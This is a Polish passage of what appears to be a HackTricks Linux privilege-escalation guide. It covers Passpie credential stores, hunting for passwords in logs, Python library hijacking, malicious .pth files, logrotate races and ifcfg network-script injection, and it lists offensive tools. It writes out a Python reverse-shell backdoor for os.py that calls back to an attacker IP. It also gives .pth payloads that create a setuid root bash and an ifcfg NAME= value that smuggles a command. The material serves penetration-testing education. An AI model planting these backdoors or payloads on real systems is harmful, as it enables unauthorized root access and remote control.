[Domyślna baza danych Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) znajduje się w `~/.passpie/`; zawiera pęk kluczy `.keys` oraz zaszyfrowane pliki poświadczeń `.pass` w katalogach grup. Widoczny katalog bazy danych wskazuje jedynie ścieżkę: potwierdź dostęp do klucza i odpowiedniego zaszyfrowanego wpisu, sprawdź, czy wymagane jest hasło główne, oraz ustal, czy odzyskane poświadczenie należy do konta z wyższymi uprawnieniami. Passpie obsługuje również [własne ścieżki do baz danych](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), więc domyślna ścieżka nie obejmuje wszystkich możliwości. Automatyczne wyszukiwanie powinno wyświetlać metadane bez eksportowania poświadczeń ani ujawniania materiału kluczowego.

### <span class="translation-source-anchor" id="logs"></span>Dzienniki

Jeśli możesz odczytywać logi, możesz znaleźć w nich **interesujące/poufne informacje**. Im dziwniejszy log, tym będzie ciekawszy (prawdopodobnie).\
Ponadto niektóre „**źle**” skonfigurowane (z backdoorami?) **logi audytu** mogą pozwalać na **zapisywanie haseł** w logach audytu, jak wyjaśniono w tym wpisie: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Do **odczytywania logów przyda się grupa** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group).

### <span class="translation-source-anchor" id="shell-files"></span>Pliki powłoki

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Wyszukiwanie poświadczeń / wyrażeń regularnych

Warto też sprawdzić pliki zawierające słowo „**hasło**” w **nazwie** lub w **treści**, a także wyszukać adresy IP, adresy e-mail i wzorce hashy w logach.\
Nie będę tutaj opisywać, jak to wszystko zrobić, ale jeśli Cię to interesuje, możesz sprawdzić ostatnie kontrole wykonywane przez [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Pliki z prawem zapisu

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Przejęcie bibliotek Pythona

Jeśli wiesz, **gdzie** zostanie uruchomiony skrypt Pythona, i **możesz zapisywać w tym** katalogu albo **modyfikować biblioteki Pythona**, możesz zmodyfikować bibliotekę systemu operacyjnego i umieścić w niej backdoora (jeśli możesz zapisywać w katalogu, w którym zostanie uruchomiony skrypt Pythona, skopiuj tam bibliotekę os.py).

Aby **umieścić backdoora w bibliotece** , wystarczy dodać na końcu biblioteki os.py następujący wiersz (zmień adres IP i port):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Plik `.pth` z prawem zapisu przetwarzany przez `site.addsitedir()`

Nie traktuj `site.addsitedir(DIR)` jako odpowiednika `sys.path.append(DIR)`. Ta funkcja przetwarza również każdy plik `*.pth` w katalogu `DIR`. Wiersz zaczynający się od `import`, po którym następuje spacja lub tabulator, jest wykonywany jako kod Pythona. Wiersze zawierające ścieżki są natomiast rozwiązywane względem katalogu site i dodawane tylko wtedy, gdy wskazane ścieżki istnieją.<sup>[[38]](#references)</sup>

Może to prowadzić do eskalacji uprawnień, gdy program Pythona uruchamiany przez sudo lub w inny sposób z podwyższonymi uprawnieniami wywołuje `site.addsitedir()` dla katalogu, w którym bieżący użytkownik lub jedna z jego grup może zapisywać. Kod z pliku `.pth` jest wykonywany podczas konfigurowania ścieżki importu przez uprzywilejowany program, zanim zostanie uruchomiona jego właściwa funkcja.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Wykonywalna zawartość pliku `.pth` musi mieścić się w jednym wierszu, ale średniki pozwalają umieścić w nim kilka instrukcji. Na przykład ścieżka wykonywania z uprawnieniami roota może utworzyć kopię Basha z ustawionym bitem setuid; uruchom Basha z opcją `-p`, aby zachował efektywny identyfikator użytkownika.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Opcja `-S` wyłącza jedynie automatyczną inicjalizację `site` przez Pythona. Nie chroni programu, który jawnie importuje `site` i wywołuje `site.addsitedir()`. Usuń katalogi zapisywalne przez atakującego z uprzywilejowanych ścieżek importu i wymagaj, aby katalog oraz jego pliki `.pth` należały wyłącznie do uprzywilejowanego administratora, który jako jedyny może w nich zapisywać.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Wykorzystanie logrotate

Uprzywilejowane zadanie `logrotate` może umożliwić zapis pliku między kontami użytkowników, jeśli faktycznie rotuje log znajdujący się w katalogu, który użytkownik o niższych uprawnieniach może podmienić lub przekierować podczas rotacji. Sam fakt, że log jest zapisywalny, to jedynie wskazówka. Sprawdź dokładnie aktywną regułę i jej dyrektywy `create`, `olddir` oraz `su`; efektywną tożsamość użytkownika harmonogramu; prawa zapisu i wyszukiwania w katalogu nadrzędnym logu; a także to, czy zainstalowana kompilacja i polityka zezwalają na zmianę miejsca docelowego. Aby zapis do pliku startowego doprowadził do wykonania poleceń, później uruchomiona uprzywilejowana powłoka musi również wczytać utworzony plik. Sprawdź harmonogram, regułę, wersję i sposób pakowania oraz metadane ścieżek, nie wywołując rotacji ani nie próbując przeprowadzać wyścigu.

> [!TIP]
> Nie traktuj wersji `3.18.0` ani żadnego samego numeru wersji jako granicy określającej podatność na wykorzystanie. [Historia zmian projektu](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) odnotowuje poprawki zabezpieczeń katalogów i dowiązań symbolicznych w wielu wydaniach, a dystrybucje mogą przenosić poprawki do starszych wersji. [Podręcznik projektu](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) zaleca użycie `su`, gdy root rotuje logi w katalogach kontrolowanych przez użytkowników bez uprawnień; zweryfikuj aktywną regułę i rzeczywiste działanie.

Więcej szczegółowych informacji o luce można znaleźć na tej stronie: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Możesz wykorzystać tę lukę za pomocą [**logrotten**](https://github.com/whotwagner/logrotten).

Ta podatność jest bardzo podobna do [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(logi nginx),** więc gdy tylko znajdziesz możliwość modyfikowania logów, sprawdź, kto nimi zarządza, i czy możesz eskalować uprawnienia, zastępując logi dowiązaniami symbolicznymi.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Odnośnik do podatności:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Plik `ifcfg-*` warto sprawdzić, gdy użytkownik o niższych uprawnieniach może go utworzyć lub zmienić **i** uprzywilejowana ścieżka aktywacji sieci odczyta właśnie ten plik. Sprawdź efektywne uprawnienia do pliku i katalogu, wybrany interfejs, zainstalowaną implementację `ifup`/`ifdown` oraz to, kto ją wywołuje. Sama możliwość zapisu do pliku nie powoduje wykonania. [Przewodnik Red Hat dotyczący sieci w RHEL 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) rozróżnia starsze skrypty sieciowe od NetworkManagera: ten drugi sam nie uruchamia tych pierwszych. [Dokumentacja RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) podaje, że domyślne `ifup`/`ifdown` korzystają z NetworkManagera, a opcjonalny pakiet zgodności ze starszymi rozwiązaniami dostarcza skrypty powłoki.

W systemie rzeczywiście korzystającym z uprzywilejowanych starszych skryptów nieujęte w cudzysłowy przypisanie w pliku `ifcfg-*` odczytywanym jako skrypt powłoki, takie jak `NAME=`, może przekroczyć granicę wykonania kodu. Zweryfikuj dokładny parser, wartość i ścieżkę aktywacji; nie zakładaj interpretacji powłoki na podstawie nazwy pliku ani obecności NetworkManagera. Wrapper dopuszczony przez sudo, który zapisuje dane wejściowe użytkownika do pliku `ifcfg-*`, a następnie wywołuje starsze `ifup`, stanowi odrębną drogę do przekroczenia tej granicy, nawet jeśli użytkownik nie może bezpośrednio edytować pliku.

Na przykład: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Zwróć uwagę na spację między Network a /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd i rc.d**

Katalog `/etc/init.d` zawiera **skrypty** dla System V init (SysVinit), **klasycznego systemu zarządzania usługami w Linuksie**. Zawiera skrypty do `start`, `stop`, `restart`, a czasem także `reload` usług. Można je wykonywać bezpośrednio lub za pośrednictwem dowiązań symbolicznych znajdujących się w `/etc/rc?.d/`. Alternatywna ścieżka w systemach Red Hat to `/etc/rc.d/init.d`.

Z kolei `/etc/init` jest związany z **Upstartem**, nowszym **systemem zarządzania usługami** wprowadzonym przez Ubuntu, który wykorzystuje pliki konfiguracyjne do zarządzania usługami. Mimo przejścia na Upstart skrypty SysVinit nadal są używane równolegle z konfiguracjami Upstarta dzięki warstwie zgodności w Upstarcie.

**systemd** to nowoczesny menedżer inicjalizacji i usług, oferujący zaawansowane funkcje, takie jak uruchamianie demonów na żądanie, zarządzanie automatycznym montowaniem oraz migawki stanu systemu. Porządkuje pliki, umieszczając pliki pakietów dystrybucji w `/usr/lib/systemd/`, a modyfikacje administratora w `/etc/systemd/system/`, usprawniając zarządzanie systemem.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Inne sztuczki

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Eskalacja uprawnień przez NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Ucieczka z ograniczonych powłok


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>Cisco – vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Frameworki rootowania Androida: nadużycia kanału menedżera

Frameworki rootowania Androida często podpinają się pod wywołanie systemowe, aby udostępnić uprzywilejowane funkcje jądra menedżerowi działającemu w przestrzeni użytkownika. Słabe uwierzytelnianie menedżera (np. sprawdzanie sygnatur na podstawie kolejności FD lub słabe hasła) może umożliwić lokalnej aplikacji podszycie się pod menedżera i uzyskanie uprawnień roota na urządzeniach, które zostały już zrootowane. Więcej informacji i szczegóły wykorzystania luki znajdziesz tutaj:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Wykrywanie usług VMware Tools — LPE (CWE-426) przez uruchamianie poleceń na podstawie wyrażeń regularnych (CVE-2025-41244)

Wykrywanie usług oparte na wyrażeniach regularnych w VMware Tools/Aria Operations może wyodrębnić ścieżkę do pliku binarnego z wierszy poleceń procesów i uruchomić go z argumentem -v w uprzywilejowanym kontekście. Zbyt liberalne wzorce (np. używające \S) mogą dopasować nasłuchujące procesy umieszczone przez atakującego w lokalizacjach z prawem zapisu (np. /tmp/httpd), co może doprowadzić do uruchomienia jako root (CWE-426: niezaufana ścieżka wyszukiwania).<sup>[[27]](#references)</sup>

Więcej informacji oraz uogólniony wzorzec, który można zastosować do innych stosów wykrywania i monitorowania, znajdziesz tutaj:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Zabezpieczenia jądra

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Więcej pomocy

[Statyczne pliki binarne Impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Narzędzia do eskalacji uprawnień w systemach Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Najlepsze narzędzie do wyszukiwania lokalnych wektorów eskalacji uprawnień w systemie Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(opcja -t)\
**Wyliczenia**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Kontrola eskalacji uprawnień w systemie Unix:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Kontroler uprawnień Linuksa:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Wyliczanie luk w jądrze systemów Linux i Mac [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Wyszukiwarka exploitów dla Linuksa:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (dostęp fizyczny):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Zbiór dodatkowych skryptów**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [0xdf – HTB Planning (eskalacja uprawnień przez interfejs Crontab, ponowne użycie danych logowania zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: sfałszowany ładunek .text_sig dla monitora uruchamianego przez cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Świąteczne wyzwanie hakerskie 2025: obejście Neighborhood Watch (przejęcie PATH przez sudo env_keep)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Podstawy eskalacji uprawnień w systemie Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Przewodnik po eskalacji uprawnień w systemie Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Atak i obrona: techniki eskalacji uprawnień w systemie Linux z 2016 roku](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Nikt nie spodziewa się wykonania polecenia!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (eskalacja uprawnień w systemie Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – omówienie ćwiczeń laboratoryjnych - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: wskazówki i porady dotyczące eskalacji uprawnień w systemie Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: narzędzie do enumeracji i eskalacji uprawnień w systemie Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [Czym jest gniazdo?](https://www.linux.com/news/what-socket/)
- [15] [Opis rozwiązania Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Dostań się do D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Pliki wykonywalne SUID — eskalacja uprawnień w systemie Linux](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, część 2 — eskalacja uprawnień w systemie Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Jak zarządzać listami ACL w systemie Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Uprawnienia roota w Red Hat/CentOS przez network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Czym jest systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (wstrzyknięcie arytmetyki Bash przez logi, pełny łańcuch)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Podręcznik GNU Bash – BASH_ENV (plik startowy dla trybu nieinteraktywnego)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Środowisko HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + eskalacja uprawnień przez dowiązanie symboliczne TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (kopiowanie pg_basebackup przez cron → bash z SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Nazwij to, a VMware to podniesie (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: eskalacja uprawnień Sudo przez chroot](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – luki w Sudo umożliwiające eskalację uprawnień: CVE-2025-32462 i CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Przeglądane](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Katalogi repozytorium PYC](https://peps.python.org/pep-3147/)
- [32] [Dokumentacja Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [problem #74 w polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet użytkownika @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com – Rejestrowanie haseł w systemie Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at – Szczegóły wyścigu w logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Dokumentacja Python 3.10 – `site` i pliki konfiguracji ścieżek](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
